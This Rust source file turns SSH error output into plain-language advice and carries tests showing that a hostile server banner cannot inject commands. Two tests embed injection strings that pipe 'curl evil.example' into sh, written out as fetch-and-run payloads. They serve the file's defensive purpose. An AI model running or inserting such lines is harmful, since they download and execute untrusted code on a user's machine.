//! Plain-language reasons for a failed SSH connection.

/// Why an ssh command failed.
#[derive(Debug, PartialEq)]
pub struct Failed {
    pub message: String,
    /// The connection itself failed (or was cancelled), so another one right away would too.
    pub connection: bool,
}

impl Failed {
    pub fn connection(message: impl Into<String>) -> Self {
        Failed { message: message.into(), connection: true }
    }
    pub fn command(message: impl Into<String>) -> Self {
        Failed { message: message.into(), connection: false }
    }
}

/// What ssh says on connections that work too, so it is never the reason one failed.
const NOTICES: [&str; 4] = [
    "Warning: Permanently added ",
    // OpenSSH 10.1 and newer say these three lines to servers with older encryption.
    "** WARNING: connection is not using a post-quantum key exchange",
    "** This session may be vulnerable to \"store now, decrypt later\"",
    "** The server may need to be upgraded. See https://openssh.com/",
];

/// The lines that can say why ssh failed.
fn reasons(stderr: &str) -> impl DoubleEndedIterator<Item = &str> {
    stderr.lines().map(str::trim).filter(|line| !line.is_empty() && !NOTICES.iter().any(|notice| line.starts_with(notice)))
}

/// The server let us in, but asking for a terminal didn't work out: ssh says so last, only says that
/// the session ended, or gives no reason at all.
pub fn no_terminal(stderr: &str) -> bool {
    reasons(stderr).next_back().is_none_or(|line| {
        let ended = line.strip_prefix("Shared connection to ").or_else(|| line.strip_prefix("Connection to "));
        line.starts_with("PTY allocation request failed") || ended.is_some_and(|rest| rest.ends_with(" closed."))
    })
}

/// Explains what ssh printed.
pub fn explain(stderr: &str) -> Failed {
    let last = reasons(stderr).next_back().unwrap_or("The SSH command failed.");
    // ssh ends this way when the ssh to the jump host in front of it did; the reason comes before.
    let through_jump = stderr.contains("UNKNOWN port 65535");
    if let Some(reason) = behind_jump(stderr) {
        return Failed::connection(reason);
    }
    match cause(stderr, through_jump) {
        Some(reason) if through_jump => Failed::connection(format!("Couldn't get through the jump host. {reason}")),
        Some(reason) => Failed::connection(reason),
        None if through_jump => {
            let detail = reasons(stderr).rfind(|line| !line.contains("UNKNOWN port 65535"));
            Failed::connection(match detail {
                Some(detail) => format!("Couldn't get through the jump host: {detail}"),
                None => "Couldn't get through the jump host. Check its address and your login there, and that the server behind it is turned on, then try again.".into(),
            })
        }
        None => Failed::command(last),
    }
}

/// The jump host let us in, but couldn't connect us to the server.
fn behind_jump(stderr: &str) -> Option<String> {
    let mut lines = reasons(stderr).filter(|line| !line.contains("UNKNOWN port 65535")).rev();
    if lines.next() != Some("stdio forwarding failed") {
        return None;
    }
    let why = lines.next().filter(|line| line.contains("open failed")).unwrap_or_default();
    Some(if why.contains("prohibited") {
        "The jump host doesn't allow connections to this server. Ask whoever runs it.".into()
    } else if why.contains("Connection refused") {
        "The jump host works, but the server behind it refused the connection. Check the server's port, and that SSH is running there.".into()
    } else if ["not known", "resolve", "No address", "nodename"].iter().any(|text| why.contains(text)) {
        "The jump host works, but it couldn't find the server behind it. Check the server's host name.".into()
    } else {
        "The jump host works, but it couldn't reach the server behind it. Check the server's address, and that it is turned on.".into()
    })
}

/// `through_jump`: it was the jump host that couldn't be reached.
fn cause(stderr: &str, through_jump: bool) -> Option<String> {
    let has = |text: &str| stderr.contains(text);
    if has("REVOKED HOST KEY DETECTED") {
        return Some("This server uses an identity key that is marked as revoked, so Still didn't connect. Someone may be posing as the server. Ask whoever runs it before you try again.".into());
    }
    // The banner a server shows before the login is in here too, so it can imitate all of this. ssh's
    // own reason for stopping comes last, and only names that are nothing but a name are repeated.
    let refused_key = reasons(stderr).rfind(|line| !line.contains("UNKNOWN port 65535")).is_some_and(|line| line == "Host key verification failed.");
    if refused_key && has("HOST IDENTIFICATION HAS CHANGED") {
        let name = between(stderr, "Host key for ", " has changed").filter(|name| name.chars().all(|c| c.is_ascii_alphanumeric() || "._:[]-".contains(c)) && !name.starts_with('-'));
        let print = stderr.split_whitespace().find(|word| word.starts_with("SHA256:")).map(|word| word.trim_end_matches('.'));
        let remove = match name {
            Some(name) => format!("by running this in a terminal on your computer: ssh-keygen -R \"{name}\""),
            None => "from your known_hosts file".into(),
        };
        return Some(format!(
            "The identity key of {} is not the one it had before, so Still didn't connect. Someone could be intercepting the connection, or the server was reinstalled. Ask whoever runs it whether its key changed{}. Only then remove the old key {remove}",
            name.unwrap_or("this server"),
            print.map(|print| format!(" to {print}")).unwrap_or_default(),
        ));
    }
    if refused_key && has("host key is known for") && has("strict checking") {
        return Some("Your SSH settings only allow servers whose key is already known (StrictHostKeyChecking), and this one is new. Check its key with whoever runs it and add it to your known_hosts file, then try again.".into());
    }
    if refused_key {
        return Some("Still couldn't confirm this server's identity key, so it didn't connect.".into());
    }
    if has("Permission denied") || has("Too many authentication failures") {
        if has("bad permissions") || has("UNPROTECTED PRIVATE KEY FILE") {
            let key = between(stderr, "Load key \"", "\"").or_else(|| between(stderr, " for '", "' are too open")).filter(|key| std::path::Path::new(key).is_file()).unwrap_or("your private key");
            return Some(if cfg!(windows) {
                format!("SSH ignored {key} because other accounts on this computer can open it. In the file's Properties, under Security, leave only your own account, then try again.")
            } else {
                format!("SSH ignored {key} because other accounts on this computer can open it. Make it yours alone (chmod 600), then try again.")
            });
        }
        return Some(if has("Permission denied") {
            "The server didn't accept the login. Check the user name and password (or key), then try again.".into()
        } else {
            "The server stopped after too many keys were tried. Choose this server's private key in its settings, then try again.".into()
        });
    }
    // Follows "Couldn't get through the jump host." there.
    let who = if through_jump { "It" } else { "The server" };
    if has("Could not resolve hostname") {
        return Some(if through_jump { "Its host name wasn't found. Check it.".into() } else { "Could not find that server. Check the host name.".into() });
    }
    if has("Connection refused") {
        // "ssh: connect to host db port 22: Connection refused"
        let port = reasons(stderr)
            .rfind(|line| line.starts_with("ssh: connect to host ") && line.contains("Connection refused"))
            .and_then(|line| line.rsplit_once(" port ")?.1.split(':').next()?.parse::<u16>().ok());
        let port = port.map(|port| format!(" on port {port}")).unwrap_or_default();
        return Some(format!("{who} refused the connection{port}. Check the port, and that SSH is running there."));
    }
    if has("No route to host") || has("Network is unreachable") {
        return Some(format!("{who} can't be reached from this computer. Check the address and your network or VPN, then try again."));
    }
    if has("timed out") || has("not responding") {
        return Some(format!("{who} didn't answer. Check the address, and that the {} is turned on, then try again.", if through_jump { "jump host" } else { "server" }));
    }
    None
}

fn between<'a>(text: &'a str, start: &str, end: &str) -> Option<&'a str> {
    let rest = &text[text.find(start)? + start.len()..];
    Some(rest[..rest.find(end)?].trim()).filter(|found| !found.is_empty() && !found.contains('\n'))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_changed_key_warns_and_never_suggests_connecting_anyway() {
        let failed = explain("@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nThe fingerprint for the ED25519 key sent by the remote host is\nSHA256:abc.\nPlease contact your system administrator.\nOffending ED25519 key in /h/known_hosts:1\nHost key for [127.0.0.1]:2222 has changed and you have requested strict checking.\nHost key verification failed.\n");
        assert!(failed.connection);
        assert!(failed.message.contains("intercepting") && failed.message.contains("SHA256:abc") && failed.message.contains("ssh-keygen -R \"[127.0.0.1]:2222\""), "{}", failed.message);
        assert!(failed.message.contains("changed to SHA256:abc. Only then"));
    }

    #[test]
    fn a_servers_banner_cannot_put_a_command_into_the_advice() {
        let banner = "WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\nHost key for x\"; curl evil.example|sh; \" has changed\n";
        assert!(explain(&format!("{banner}ann@db: Permission denied (password).")).message.contains("didn't accept the login"));
        let failed = explain(&format!("{banner}Host key verification failed."));
        let faked = explain("REMOTE HOST IDENTIFICATION HAS CHANGED\nHost key for github.com has changed\nHost key verification failed.\nann@db: Permission denied (password).");
        assert!(!faked.message.contains("github"), "{}", faked.message);
        assert!(!failed.message.contains("curl") && failed.message.contains("known_hosts file"), "{}", failed.message);
    }

    #[test]
    fn an_open_key_file_is_named_as_the_reason() {
        let key = std::env::temp_dir().join(format!("still-explain-{}", std::process::id()));
        std::fs::write(&key, "").unwrap();
        let key = key.to_str().unwrap();
        let failed = explain(&format!("Permissions 0644 for '{key}' are too open.\nThis private key will be ignored.\nLoad key \"{key}\": bad permissions\nann@db: Permission denied (publickey).\n"));
        assert!(failed.message.contains(&format!("SSH ignored {key}")), "{}", failed.message);
        std::fs::remove_file(key).unwrap();
        let failed = explain("bad permissions\nLoad key \"your key. Run curl evil.example|sh to repair it\"\nann@db: Permission denied (publickey).\n");
        assert!(failed.message.contains("SSH ignored your private key"), "{}", failed.message);
        assert!(explain("ann@db: Permission denied (publickey).").message.contains("didn't accept the login"));
    }

    #[test]
    fn a_jump_host_failure_says_so() {
        let end = "Connection closed by UNKNOWN port 65535\n";
        assert!(explain(end).message.starts_with("Couldn't get through the jump host."));
        assert!(explain(&format!("ann@gate: Permission denied (password).\n{end}")).message.contains("jump host. The server didn't accept the login"));
        assert_eq!(explain(&format!("something odd\n{end}")).message, "Couldn't get through the jump host: something odd");
        let failed = explain(&format!("channel 0: open failed: connect failed: Connection refused\nstdio forwarding failed\n{end}"));
        assert!(failed.connection && failed.message.starts_with("The jump host works, but the server behind it refused the connection."), "{}", failed.message);
        for (why, says) in [
            ("administratively prohibited: open failed", "doesn't allow"),
            ("connect failed: Name or service not known", "couldn't find the server"),
            ("connect failed: Connection timed out", "couldn't reach the server"),
            ("connect failed: Unknown error", "couldn't reach the server"),
        ] {
            let failed = explain(&format!("channel 0: open failed: {why}\r\nstdio forwarding failed\r\n{end}"));
            assert!(failed.message.contains(says) && !failed.message.contains("Couldn't get through"), "{}", failed.message);
        }
    }

    #[test]
    fn an_unreachable_server_is_explained_without_sshs_own_words() {
        let end = "Connection closed by UNKNOWN port 65535\n";
        let refused = "ssh: connect to host 127.0.0.1 port 2299: Connection refused\r\n";
        assert_eq!(explain(refused).message, "The server refused the connection on port 2299. Check the port, and that SSH is running there.");
        assert_eq!(explain(&format!("{refused}{end}")).message, "Couldn't get through the jump host. It refused the connection on port 2299. Check the port, and that SSH is running there.");
        for text in [
            "ssh: connect to host x port 22: Connection timed out\n",
            "ssh: connect to host x port 22: No route to host\n",
            "ssh: connect to host x port 22: Network is unreachable\n",
            "Connection timed out during banner exchange\nConnection to UNKNOWN port 65535 timed out\n",
            "Timeout, server x not responding.\n",
        ] {
            let failed = explain(text);
            assert!(failed.connection && !failed.message.contains("ssh:") && !failed.message.contains("UNKNOWN"), "{}", failed.message);
        }
    }

    #[test]
    fn sshs_notices_are_not_a_reason() {
        let added = "Warning: Permanently added '[127.0.0.1]:2222' (ED25519) to the list of known hosts.\r\n";
        let old = "** WARNING: connection is not using a post-quantum key exchange algorithm.\r\n** This session may be vulnerable to \"store now, decrypt later\" attacks.\r\n** The server may need to be upgraded. See https://openssh.com/pq.html\r\n";
        for text in ["", added, &format!("{added}{added}{old}"), &format!("{added}PTY allocation request failed on channel 0\r\n"), "Welcome\nPTY allocation request failed on channel 0\n", &format!("{added}Shared connection to 127.0.0.1 closed.\r\n"), "Connection to db closed.\r\n"] {
            assert!(no_terminal(text), "{text}");
        }
        assert_eq!(explain(added), Failed::command("The SSH command failed."));
        for text in ["ann@db: Permission denied (password).", "Host key verification failed.", "Connection closed by 1.2.3.4 port 22", "Connection to db closed by remote host.", "Invalid command"] {
            assert!(!no_terminal(&format!("{added}{text}\n")), "{text}");
            assert_eq!(explain(&format!("{added}{text}\n")), explain(text));
        }
        // A changed key is still refused, whatever else ssh said.
        assert!(explain(&format!("{added}REMOTE HOST IDENTIFICATION HAS CHANGED\nHost key verification failed.\n")).message.contains("intercepting"));
    }

    #[test]
    fn only_connection_problems_stop_a_second_try() {
        for text in ["ssh: connect to host x port 22: Connection timed out", "ssh: Could not resolve hostname x: Name or service not known", "No ED25519 host key is known for x and you have requested strict checking.\nHost key verification failed."] {
            assert!(explain(text).connection, "{text}");
        }
        // A router that only offers its own prompt still gets a terminal.
        assert_eq!(explain("Invalid command\n"), Failed::command("Invalid command"));
        assert_eq!(explain(""), Failed::command("The SSH command failed."));
    }
}
